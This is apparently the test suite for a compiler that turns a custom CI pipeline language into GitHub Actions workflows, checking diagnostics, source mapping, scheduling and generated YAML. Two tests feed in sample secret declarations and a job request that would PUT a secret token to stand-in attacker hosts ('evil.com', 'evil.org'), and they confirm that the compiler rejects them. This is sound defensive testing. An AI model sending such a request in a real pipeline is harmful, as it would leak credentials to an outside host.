import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { lower, analyze } from "../src/compiler.mjs";
import { read, compile } from "../src/build.mjs";
import { workflow, graph } from "../src/render.mjs";
import { parse } from "yaml";
for (let i = 1001; i <= 1009; i++)
  test("CI" + i, () => {
    const fileName = "test/fixtures/bad-" + i + ".ci",
      source = readFileSync(fileName, "utf8");
    const { diagnostics } = lower({ fileName, source });
    assert.equal(diagnostics[0]?.code, "CI" + i);
    if (i === 1003) {
      assert.equal(diagnostics[0].line, 3);
      assert.match(diagnostics[0].message, /A -> B -> C -> A/);
    }
    if (i === 1005) assert.equal(diagnostics.length, 2);
  });
test("check reports all input errors in argument order", () => {
  const result = spawnSync(
    process.execPath,
    [
      "bin/civibe.mjs",
      "check",
      "test/fixtures/bad-1005.ci",
      "examples/merge-queue.ci",
      "test/fixtures/missing.ci",
      "test/fixtures/bad-1003.ci",
    ],
    { encoding: "utf8" },
  );
  assert.equal(result.status, 1);
  assert.equal(result.stdout, "");
  const lines = result.stderr.trimEnd().split("\n");
  assert.equal(lines.length, 4, result.stderr);
  assert.match(lines[0], /^test\/fixtures\/bad-1005\.ci\(1,13\): CI1005 /);
  assert.match(lines[1], /^test\/fixtures\/bad-1005\.ci\(1,30\): CI1005 /);
  assert.match(lines[2], /ENOENT.*missing\.ci/);
  assert.match(lines[3], /^test\/fixtures\/bad-1003\.ci\(3,9\): CI1003 /);
});
test("ordinary Vibe is unchanged and segments copy identical columns", () => {
  const source =
    'const job = { pipeline: "}" }\neffect function foo() { return job.pipeline }\n';
  assert.equal(lower({ source }).code, source);
  const m = read("examples/monorepo-ci.ci");
  assert.equal(m.source.split("\n").length, m.code.split("\n").length);
  const slice = (s, p) =>
    s.split("\n")[p.line - 1].slice(p.column - 1, p.column - 1 + p.length);
  for (const seg of m.segments)
    assert.equal(slice(m.source, seg.source), slice(m.code, seg.lowered));
  assert.match(
    m.code,
    /try.all \[step\("Lint"\), step\("Typecheck"\), step\("Unit"\)\]/,
  );
});
test("vibe --noEmit maps real failures to original line", () => {
  assert.throws(
    () => compile([read("test/fixtures/bad-type.ci")]),
    /bad-type\.ci\(4,\d+\): error TS2322/,
  );
});
test("reject insecure hosts and environment reads", () => {
  for (const host of ["http://localhost", "https://evil.com", "*.com"]) {
    const m = analyze({
      source: 'secret T { hosts ["' + host + '"]; methods [PUT] }',
    });
    assert.equal(m.diagnostics[0]?.code, "CI1001");
  }
  const m = analyze({
    source:
      'secret TOKEN { hosts ["example.org"]; methods [PUT] }\nconst t = process.env.TOKEN',
  });
  assert.equal(m.diagnostics[0]?.code, "CI1009");
});
test("deterministic least-privilege shim and graph", () => {
  const m = read("examples/monorepo-ci.ci");
  assert.match(graph(m), /j_Build --> j_E2E/);
  const yaml = workflow(m);
  assert.equal(yaml, workflow(m));
  const w = parse(yaml);
  assert.equal(w.permissions.contents, "read");
  assert.equal(
    w.jobs.pipeline.steps.at(-1).run,
    "npx --no-install civibe run examples/monorepo-ci.ci",
  );
  assert.doesNotMatch(yaml, /NPM_TOKEN|--approve/);
});
test("literal requests are constrained before execution", () => {
  const source =
    'secret T { hosts ["example.org"]; methods [PUT] }\njob Push { secrets [T]; timeout "5 seconds"; run(ctx) { try ctx.request("T","PUT","https://evil.org/","") } }';
  assert.equal(lower({ source }).diagnostics[0]?.code, "CI1009");
  assert.deepEqual(
    lower({ source: source.replace("evil.org", "example.org") }).diagnostics,
    [],
  );
});
test("multiline schema and inline expressions keep original lines and columns", () => {
  const source =
    'artifact DataSet { type schema {\n value: string\n }; path "dist/**" }\njob Read { timeout "5 seconds"; run(ctx) { const n: number = "bad" } }';
  const result = lower({ source });
  assert.equal(result.code.split("\n")[1], " value: string");
  const line = source.split("\n")[3],
    column = line.indexOf("n: number") + 1;
  assert.throws(
    () => compile([{ ...analyze({ source, fileName: "inline.ci" }) }]),
    (e) => e.message.includes("inline.ci(4," + column + ")"),
  );
});
test("regex literals containing braces follow operators", () => {
  for (const expression of [
    'true && /\\{/.test("{")',
    'false || /=\\{/.test("={")',
    'false || /\\{/.test("{")',
    '!/\\{/.test("{")',
    'true ? /\\{/.test("{") : false',
    '"" + /\\{/.source',
    '"}" === /[}]/.source',
    '"}" !== /[}]/.source',
    '"}" == /[}]/.source',
    '"}" != /[}]/.source',
    "4! / 2",
  ]) {
    const source =
      'job A { timeout "5 seconds"; run(ctx) { const x = ' +
      expression +
      " } }";
    assert.deepEqual(lower({ source }).diagnostics, [], expression);
  }
});
test("Actions limit covers declared timeouts, waves and retries", () => {
  const minutes = (timeout, retries = 0) => {
    const job = (name, needs) =>
      `job ${name} { timeout "${timeout}"; retries ${retries}; needs [${needs}]; run(ctx) { ctx.log("ok") } }\n`;
    const m = analyze({
      fileName: "long.ci",
      source:
        job("A", "") +
        job("B", "") +
        job("C", "A, B") +
        "pipeline Long { on [pull_request]; jobs [A, B, C] }",
    });
    assert.deepEqual(m.diagnostics, []);
    return parse(workflow(m)).jobs.pipeline["timeout-minutes"];
  };
  assert.equal(minutes("1 minute"), 30);
  assert.equal(minutes("45 minutes"), 101);
  assert.equal(minutes("45 minutes", 1), 191);
  assert.equal(minutes("6 hours"), 360);
});
test("each of 64 four-job DAGs schedules each job once at its longest dependency depth", () => {
  const names = ["A", "B", "C", "D"];
  const edges = names.flatMap((from, i) =>
    names.slice(i + 1).map((to) => [from, to]),
  );
  for (let mask = 0; mask < 1 << edges.length; mask++) {
    const needs = new Map(names.map((name) => [name, []]));
    edges.forEach(([from, to], bit) => {
      if (mask & (1 << bit)) needs.get(to).push(from);
    });
    const depth = new Map();
    const jobs = names.map((name) => {
      const deps = needs.get(name);
      depth.set(name, Math.max(0, ...deps.map((dep) => depth.get(dep) + 1)));
      return `job ${name} { timeout "5 seconds"; needs [${deps.join(", ")}]; run(ctx) { ctx.log("ok") } }`;
    });
    // Reverse the pipeline order so it cannot stand in for dependency order.
    const source = jobs.join("\n") +
      "\npipeline Build { on [pull_request]; jobs [D, C, B, A] }";
    const { diagnostics, waves } = analyze({ source, fileName: "graph.ci" });
    assert.deepEqual(diagnostics, [], `graph ${mask}`);
    assert.deepEqual(waves.flat().sort(), names, `graph ${mask}`);
    waves.forEach((wave, index) => {
      for (const name of wave)
        assert.equal(index, depth.get(name), `graph ${mask}, job ${name}`);
    });
  }
});
test("committed evidence shim matches the renderer", () => {
  assert.equal(
    readFileSync("docs/evidence/shim.yml", "utf8"),
    workflow(read("examples/monorepo-ci.ci")) + "\n",
  );
});
test("typed artifacts catch incorrect producer and consumer fields", () => {
  const source =
    'artifact Bundle { type schema { count: number }; path "dist/**" }\njob A { timeout "2 seconds"; produces Bundle; run(ctx) { return { count:"wrong" } } }\njob B { timeout "1 second"; needs [A]; consumes [Bundle]; run(ctx) { ctx.log(ctx.artifacts.Bundle.missing) } }';
  assert.throws(
    () => compile([analyze({ source, fileName: "artifact.ci" })]),
    (e) =>
      e.message.includes("artifact.ci(2,") &&
      e.message.includes("artifact.ci(3,"),
  );
});
